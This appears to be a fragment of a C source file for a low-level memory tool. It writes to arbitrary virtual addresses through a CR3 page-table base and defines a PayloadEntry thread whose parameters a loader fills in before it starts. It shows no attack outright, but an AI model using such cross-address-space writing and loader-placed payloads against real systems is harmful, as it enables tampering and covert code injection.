int rr_write(u64 cr3, u64 va, const void* buf, u64 len) {
    return engine_mem_access(&g_ctx, &g_ops, &g_cache, cr3, va, (void*)buf, len, 1);
}
#include "gui.c"

/* thread entry — the params block lives in the .params section, filled by
   the loader before the thread starts */
void PayloadEntry(void* unused) {
    (void)unused;
    g_prm = &g_params_block;
    robrun_params* prm = (robrun_params*)&g_params_block;
    prm->out_status = 101;                 /* entry reached */
    if (prm->magic != ROBRUN_PARAMS_MAGIC || prm->api_version != ROBRUN_PARAMS_VERSION)
        return;
    prm->out_status = 102;                 /* params valid */
    payload_body(prm);
}
